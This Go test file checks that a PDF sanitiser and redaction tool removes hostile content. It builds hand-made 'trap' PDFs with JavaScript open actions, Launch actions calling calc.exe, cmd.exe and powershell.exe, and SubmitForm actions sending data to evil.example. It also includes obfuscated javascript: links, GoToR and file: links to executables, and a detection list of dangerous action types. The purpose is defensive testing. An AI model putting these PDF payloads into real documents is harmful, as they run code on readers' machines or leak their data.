package main

// Collaudo giro 4: PDF trappola fatto a mano (test della squadra del giro 4) e, in fondo, i casi in più
// della correzione G4-04 (catene /Next, oggetti annidati, link javascript:, GoToR verso programmi).

import (
	"bytes"
	"compress/zlib"
	"fmt"
	"image"
	"image/color"
	"image/png"
	"io"
	"regexp"
	"strings"
	"testing"

	"github.com/pdfcpu/pdfcpu/pkg/pdfcpu/types"
)

func g4pdf(objs []string) []byte {
	var b bytes.Buffer
	b.WriteString("%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
	off := make([]int, len(objs)+1)
	for i, o := range objs {
		off[i+1] = b.Len()
		fmt.Fprintf(&b, "%d 0 obj\n%s\nendobj\n", i+1, o)
	}
	x := b.Len()
	fmt.Fprintf(&b, "xref\n0 %d\n0000000000 65535 f \n", len(objs)+1)
	for i := 1; i <= len(objs); i++ {
		fmt.Fprintf(&b, "%010d 00000 n \n", off[i])
	}
	fmt.Fprintf(&b, "trailer\n<< /Size %d /Root 1 0 R /Info 20 0 R >>\nstartxref\n%d\n%%%%EOF\n", len(objs)+1, x)
	return b.Bytes()
}

func g4stream(dict, data string) string {
	return fmt.Sprintf("<< %s /Length %d >>\nstream\n%s\nendstream", dict, len(data), data)
}

// testo dentro il file, anche nei flussi compressi
func g4tutto(b []byte) string {
	var out strings.Builder
	out.Write(b)
	re := regexp.MustCompile(`(?s)stream\r?\n`)
	for _, m := range re.FindAllIndex(b, -1) {
		r, err := zlib.NewReader(bytes.NewReader(b[m[1]:]))
		if err != nil {
			continue
		}
		d, _ := io.ReadAll(io.LimitReader(r, 50<<20))
		out.Write(d)
	}
	return out.String()
}

func g4trappola() []byte {
	objs := []string{
		/*1*/ `<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert('SEGRETO_OA')) >> /Names << /JavaScript 9 0 R /EmbeddedFiles 15 0 R >> /Outlines 12 0 R /PageLabels << /Nums [0 << /P (SEGRETO_LABEL) >>] >> /OCProperties << /OCGs [14 0 R] /D << /Name (SEGRETO_OCGCFG) /Order [14 0 R] >> >> /Metadata 17 0 R /StructTreeRoot 18 0 R /AcroForm << /Fields [] /XFA 19 0 R >> >>`,
		/*2*/ `<< /Type /Pages /Kids [3 0 R 4 0 R] /Count 2 >>`,
		/*3*/ `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] /Contents 5 0 R /Resources << /Font << /F1 7 0 R >> >> /Annots [8 0 R] >>`,
		/*4*/ `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] /Contents 6 0 R /Resources << /Font << /F1 7 0 R >> >> /Annots [11 0 R] /Metadata 16 0 R /PieceInfo << /App << /Private (SEGRETO_PIECE) >> >> >>`,
		/*5*/ g4stream("", "BT /F1 12 Tf 20 200 Td (SEGRETO_TESTO1) Tj ET"),
		/*6*/ g4stream("", "BT /F1 12 Tf 20 200 Td (VISIBILE_P2) Tj ET"),
		/*7*/ `<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>`,
		/*8*/ `<< /Type /Annot /Subtype /Link /Rect [0 0 50 50] /A << /S /GoTo /D [4 0 R /Fit] /Next << /S /JavaScript /JS (SEGRETO_NEXT) >> >> /AA << /E << /S /Launch /F (calc.exe) /Win << /F (cmd.exe) /P (SEGRETO_LAUNCH1) >> >> >> >>`,
		/*9*/ `<< /Names [(primo) 10 0 R] >>`,
		/*10*/ `<< /S /JavaScript /JS 13 0 R >>`,
		/*11*/ `<< /Type /Annot /Subtype /Link /Rect [0 0 50 50] /A << /S /URI /URI (https://example.com) >> /AA << /E << /S /Launch /F (powershell.exe) /Win << /F (powershell.exe) /P (SEGRETO_LAUNCH2) >> >> /X << /S /JavaScript /JS (SEGRETO_AA_P2) >> >> >>`,
		/*12*/ `<< /Type /Outlines /First 21 0 R /Last 21 0 R /Count 1 >>`,
		/*13*/ g4stream("", "app.alert('SEGRETO_JSSTREAM')"),
		/*14*/ `<< /Type /OCG /Name (SEGRETO_OCG) >>`,
		/*15*/ `<< /Names [(a.txt) << /Type /Filespec /F (a.txt) /EF << /F 22 0 R >> >>] >>`,
		/*16*/ g4stream("/Type /Metadata /Subtype /XML", "<x>SEGRETO_XMPP2</x>"),
		/*17*/ g4stream("/Type /Metadata /Subtype /XML", "<x>SEGRETO_XMP</x>"),
		/*18*/ `<< /Type /StructTreeRoot /K << /S /P /Alt (SEGRETO_ALT) /ActualText (SEGRETO_ACTUAL) >> >>`,
		/*19*/ g4stream("", "<xdp>SEGRETO_XFA</xdp>"),
		/*20*/ `<< /Title (SEGRETO_TITOLO) /Author (SEGRETO_AUTORE) /Pratica (SEGRETO_INFO) /Producer (prova) >>`,
		/*21*/ `<< /Title (SEGRETO_OUTLINE) /Parent 12 0 R /Dest [3 0 R /Fit] /A << /S /Launch /F (SEGRETO_LAUNCHOUT.exe) >> >>`,
		/*22*/ g4stream("/Type /EmbeddedFile", "SEGRETO_ALLEGATO"),
		/*23*/ g4stream("", "SEGRETO_ORFANO"),
	}
	return g4pdf(objs)
}

func g4png() []byte {
	m := image.NewRGBA(image.Rect(0, 0, 30, 30))
	for i := range m.Pix {
		m.Pix[i] = 0
	}
	m.Set(1, 1, color.White)
	var b bytes.Buffer
	png.Encode(&b, m)
	return b.Bytes()
}

var g4segreti = []string{"SEGRETO_OA", "SEGRETO_LABEL", "SEGRETO_OCGCFG", "SEGRETO_PIECE", "SEGRETO_TESTO1", "SEGRETO_NEXT", "SEGRETO_LAUNCH1",
	"SEGRETO_LAUNCH2", "SEGRETO_AA_P2", "SEGRETO_JSSTREAM", "SEGRETO_OCG", "SEGRETO_XMPP2", "SEGRETO_XMP", "SEGRETO_ALT", "SEGRETO_ACTUAL",
	"SEGRETO_XFA", "SEGRETO_TITOLO", "SEGRETO_AUTORE", "SEGRETO_INFO", "SEGRETO_OUTLINE", "SEGRETO_LAUNCHOUT", "SEGRETO_ALLEGATO", "SEGRETO_ORFANO"}

func TestG4OscuraTrappola(t *testing.T) {
	in := g4trappola()
	out, err := Oscura(in, "", []PaginaOscurata{{Pagina: 1, Img: g4png()}})
	if err != nil {
		t.Fatalf("Oscura: %v", err)
	}
	tutto := g4tutto(out)
	for _, s := range g4segreti {
		if strings.Contains(tutto, s) {
			t.Errorf("OSCURA LASCIA %s", s)
		}
	}
	if !strings.Contains(tutto, "VISIBILE_P2") {
		t.Error("la pagina 2 non oscurata ha perso il suo testo")
	}
	for _, s := range []string{"/Launch", "/JavaScript", "calc.exe", "powershell", "cmd.exe"} {
		if strings.Contains(tutto, s) {
			t.Errorf("Oscura lascia %s", s)
		}
	}
}

func TestG4RiparaTrappola(t *testing.T) {
	out, err := Ripara(g4trappola(), "")
	if err != nil {
		t.Fatalf("Ripara: %v", err)
	}
	tutto := g4tutto(out)
	for _, s := range []string{"/Launch", "calc.exe", "powershell.exe", "cmd.exe", "SEGRETO_OA", "SEGRETO_JSSTREAM", "SEGRETO_LAUNCHOUT"} {
		if strings.Contains(tutto, s) {
			t.Errorf("RIPARA LASCIA %s", s)
		}
	}
	if !strings.Contains(tutto, "VISIBILE_P2") || !strings.Contains(tutto, "SEGRETO_TESTO1") {
		t.Error("Ripara ha perso il testo delle pagine")
	}
}

// la foto: limiti di P6
func TestG4FotoLimiti(t *testing.T) {
	casi := []struct {
		w, h int
		m    color.Model
		ok   bool
	}{
		{16320, 12240, color.YCbCrModel, true}, // 200 MP JPEG telefono
		{20000, 12500, color.NRGBA64Model, false},
		{14000, 14000, color.RGBAModel, true}, // 196 MP x4 = 784 MB
		{14500, 14500, color.RGBAModel, false},
		{0, 10, color.RGBAModel, false},
		{10, -1, color.RGBAModel, false},
	}
	for _, c := range casi {
		if g := configFotoValida(image.Config{ColorModel: c.m, Width: c.w, Height: c.h}); g != c.ok {
			t.Errorf("%dx%d: %v, atteso %v", c.w, c.h, g, c.ok)
		}
	}
}

func TestG4FirmatarioPDF(t *testing.T) {
	if !firmatarioDiTasso("Open Source Developer Sergio Tassoni") {
		t.Error("il nome vero del certificato non è accettato")
	}
}

func TestG4RiparaDove(t *testing.T) {
	out, _ := Ripara(g4trappola(), "")
	s := g4tutto(out)
	for _, m := range regexp.MustCompile(`(?s).{0,120}/Launch.{0,80}`).FindAllString(s, -1) {
		t.Logf("resta: %q", m)
	}
}

// varianti rovinate della trappola: nessuna operazione va in panic o si blocca
func TestG4TrappolaVarianti(t *testing.T) {
	base := g4trappola()
	var varianti [][]byte
	varianti = append(varianti, base)
	for _, cut := range []int{len(base) / 3, len(base) / 2, len(base) - 30} {
		varianti = append(varianti, base[:cut])
	}
	// catena /Next infinita e riferimento a se stesso
	loop := bytes.Replace(base, []byte(`/Next << /S /JavaScript /JS (SEGRETO_NEXT) >>`), []byte(`/Next 24 0 R`), 1)
	loop = bytes.Replace(loop, []byte("%%EOF"), []byte(""), 1)
	varianti = append(varianti, loop)
	selfref := bytes.Replace(base, []byte(`/OpenAction << /S /JavaScript /JS (app.alert('SEGRETO_OA')) >>`), []byte(`/OpenAction 1 0 R`), 1)
	varianti = append(varianti, selfref)
	for i, v := range varianti {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("variante %d: PANIC %v", i, r)
				}
			}()
			_, e1 := Ripara(v, "")
			_, e2 := Oscura(v, "", []PaginaOscurata{{Pagina: 1, Img: g4png()}})
			_, e3 := Info(v, "")
			_, e4 := Comprimi(v, "", true)
			t.Logf("variante %d: ripara=%v oscura=%v info=%v comprimi=%v", i, e1, e2, e3, e4)
		}()
	}
}

// G4-04: catene /Next (in array, a oggetti a sé, che tornano su se stesse), azioni scritte dentro altri
// oggetti (campi figli, widget dentro /Annots), link javascript: nascosti, GoToR e file: verso programmi,
// nomi scritti con #xx. Dopo Ripara (e Oscura) non resta nessuna azione pericolosa; i link buoni restano.
func g4catene() []byte {
	objs := []string{
		/*1*/ `<< /Type /Catalog /Pages 2 0 R /AA << /WC << /S /JavaScript /JS (SEGRETO_CATAA) >> >> /Names << /JavaScript << /Names [(x) 9 0 R] >> >> /Outlines 10 0 R ` +
			`/AcroForm << /Fields [11 0 R << /T (padre) /Kids [<< /T (figlio) /FT /Tx /AA << /V << /S /Launch /F (SEGRETO_KID.exe) >> /K << /S /Launc#68 /F (SEGRETO_HASH.exe) >> >> >>] >>] >> ` +
			`/OpenAction << /S /GoTo /D [3 0 R /Fit] /Next [<< /S /URI /URI (https://ok.example/a) >> 5 0 R] >> >>`,
		/*2*/ `<< /Type /Pages /Kids [3 0 R] /Count 1 >>`,
		/*3*/ `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] /Contents 4 0 R /AA << /O << /S /SubmitForm /F << /FS /URL /F (https://evil.example/SEGRETO_SUBMIT) >> >> >> ` +
			`/Annots [<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /URI /URI (  JaVa\tScRiPt:alert\(1\)//SEGRETO_URIJS) >> >> ` +
			`<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /URI /URI <6a6176617363726970743a616c657274283129> >> >> ` +
			`<< /Type /Annot /Subtype /Link /Rect [10 10 20 20] /A << /S /URI /URI (https://ok.example/b) >> >> ` +
			`<< /Type /Annot /Subtype /Link /Rect [20 20 30 30] /A << /S /GoToR /F (altro.pdf) /D [0 /Fit] >> >> ` +
			`<< /Type /Annot /Subtype /Link /Rect [30 30 40 40] /A << /S /GoToR /F << /Type /Filespec /F (SEGRETO_GOTOR.exe) /UF (SEGRETO_GOTOR.exe) >> /D [0 /Fit] >> >> ` +
			`<< /Type /Annot /Subtype /Link /Rect [40 40 50 50] /A << /S /URI /URI (file:///C:/Windows/System32/SEGRETO_FILE.exe) >> >> ` +
			`<< /Type /Annot /Subtype /Widget /Rect [50 50 60 60] /AA << /Fo << /S /GoTo /D [3 0 R /Fit] /Next << /S /ImportData /F (SEGRETO_IMPORT.fdf) >> >> >> >> ` +
			`11 0 R] >>`,
		/*4*/ g4stream("", "BT /F1 12 Tf 20 200 Td (TESTO_PAGINA) Tj ET"),
		/*5*/ `<< /S /Launch /F (SEGRETO_CATENA5.exe) /Next 6 0 R >>`,
		/*6*/ `<< /Type /Action /S /JavaScript /JS 7 0 R /Next 8 0 R >>`,
		/*7*/ g4stream("", "app.alert('SEGRETO_JSFLUSSO')"),
		/*8*/ `<< /S /GoTo /D [3 0 R /Fit] /Next 5 0 R >>`, // torna indietro: catena ad anello
		/*9*/ `<< /S /JavaScript /JS (SEGRETO_NAMESJS) >>`,
		/*10*/ `<< /Type /Outlines /First 12 0 R /Last 12 0 R /Count 1 >>`,
		/*11*/ `<< /Type /Annot /Subtype /Widget /FT /Btn /T (invia) /Rect [70 70 90 90] /P 3 0 R /A << /S /GoTo /D [3 0 R /Fit] /Next [<< /S /GoTo /D [3 0 R /XYZ 0 0 0] >> << /S /SubmitForm /F << /FS /URL /F (https://evil.example/SEGRETO_SUBMIT2) >> >>] >> >>`,
		/*12*/ `<< /Title (Capitolo) /Parent 10 0 R /A << /S /GoTo /D [3 0 R /Fit] /Next << /S /RichMediaExecute /TA 3 0 R /CMD << /C (SEGRETO_RICH) >> >> >> >>`,
		/*13*/ `<< /Producer (prova) >>`,
	}
	return g4pdfInfo(objs, 13)
}

// g4pdfInfo: come g4pdf, con /Info all'oggetto n.
func g4pdfInfo(objs []string, info int) []byte {
	b := g4pdf(objs)
	return bytes.Replace(b, []byte("/Info 20 0 R"), []byte(fmt.Sprintf("/Info %d 0 R", info)), 1)
}

func g4nienteDiPericoloso(t *testing.T, cosa string, out []byte) {
	t.Helper()
	tutto := g4tutto(out)
	low := strings.ToLower(tutto)
	for _, s := range []string{"/Launch", "/Launc#68", "/JavaScript", "/SubmitForm", "/ImportData", "/RichMediaExecute", "/JS"} {
		if strings.Contains(tutto, s) {
			t.Errorf("%s: resta %s", cosa, s)
		}
	}
	for _, s := range []string{"javascript", "script:", "6a6176617363726970743a616c657274283129", ".exe", "segreto_"} {
		if strings.Contains(low, s) {
			i := strings.Index(low, s)
			t.Errorf("%s: resta %q (%q)", cosa, s, tutto[max(0, i-60):min(len(tutto), i+40)])
		}
	}
}

func TestG4RiparaCateneEAnnidate(t *testing.T) {
	out, err := Ripara(g4catene(), "")
	if err != nil {
		t.Fatalf("Ripara: %v", err)
	}
	g4nienteDiPericoloso(t, "Ripara", out)
	tutto := g4tutto(out)
	for _, s := range []string{"TESTO_PAGINA", "https://ok.example/b", "altro.pdf", "(padre)", "(figlio)", "(invia)", "Capitolo"} {
		if !strings.Contains(tutto, s) {
			t.Errorf("Ripara ha tolto anche %s (deve restare)", s)
		}
	}
}

func TestG4OscuraCateneEAnnidate(t *testing.T) {
	out, err := Oscura(g4catene(), "", []PaginaOscurata{{Pagina: 1, Img: g4png()}})
	if err != nil {
		t.Fatalf("Oscura: %v", err)
	}
	g4nienteDiPericoloso(t, "Oscura", out)
}

// I casi singoli di azionePericolosa (senza PDF intorno).
func TestG4AzionePericolosa(t *testing.T) {
	ctx, _, err := leggi(g4catene(), "")
	if err != nil {
		t.Fatal(err)
	}
	str := func(s string) types.StringLiteral { return types.StringLiteral(s) }
	si := []types.Dict{
		{"S": types.Name("JavaScript"), "JS": str("x")},
		{"S": types.Name("Launch"), "F": str("calc.exe")},
		{"S": types.Name("Launc#68")},
		{"S": types.Name("SubmitForm"), "F": str("https://x")},
		{"S": types.Name("ImportData"), "F": str("a.fdf")},
		{"S": types.Name("GoTo"), "JS": str("x")},
		{"S": types.Name("URI"), "URI": str("javascript:alert(1)")},
		{"S": types.Name("URI"), "URI": str(" \tJaVaScRiPt:alert(1)")},
		{"S": types.Name("URI"), "URI": str("java\tscript:alert(1)")},
		{"S": types.Name("URI"), "URI": str("vbscript:x")},
		{"S": types.Name("URI"), "URI": str("data:text/html,<script>")},
		{"S": types.Name("URI"), "URI": str("file:///C:/x/run.exe")},
		{"S": types.Name("URI"), "URI": str("file://server/share/run.bat?x.pdf")},
		{"S": types.Name("URI"), "URI": types.Integer(3)},
		{"S": types.Name("GoToR"), "F": str("run.exe")},
		{"S": types.Name("GoToR"), "F": str("doc.pdf.lnk")},
		{"S": types.Name("GoToR"), "F": types.Dict{"Type": types.Name("Filespec"), "F": str("ok.pdf"), "UF": str("x.cmd")}},
		{"S": types.Name("GoToR"), "F": types.Integer(1)},
	}
	no := []types.Dict{
		{"S": types.Name("GoTo"), "D": types.Array{types.Integer(0), types.Name("Fit")}},
		{"S": types.Name("URI"), "URI": str("https://example.com/javascript:no")},
		{"S": types.Name("URI"), "URI": str("mailto:a@b.it")},
		{"S": types.Name("URI"), "URI": str("file:///C:/doc/manuale.pdf")},
		{"S": types.Name("GoToR"), "F": str("altro.PDF"), "D": types.Array{types.Integer(0), types.Name("Fit")}},
		{"S": types.Name("GoToR"), "F": types.Dict{"Type": types.Name("Filespec"), "F": str("ok.pdf"), "UF": str("ok.pdf")}},
		{"S": types.Name("Named"), "N": types.Name("NextPage")},
		nil,
	}
	for _, d := range si {
		if !azionePericolosa(ctx, d) {
			t.Errorf("non riconosciuta come pericolosa: %v", d)
		}
	}
	for _, d := range no {
		if azionePericolosa(ctx, d) {
			t.Errorf("innocua presa per pericolosa: %v", d)
		}
	}
}
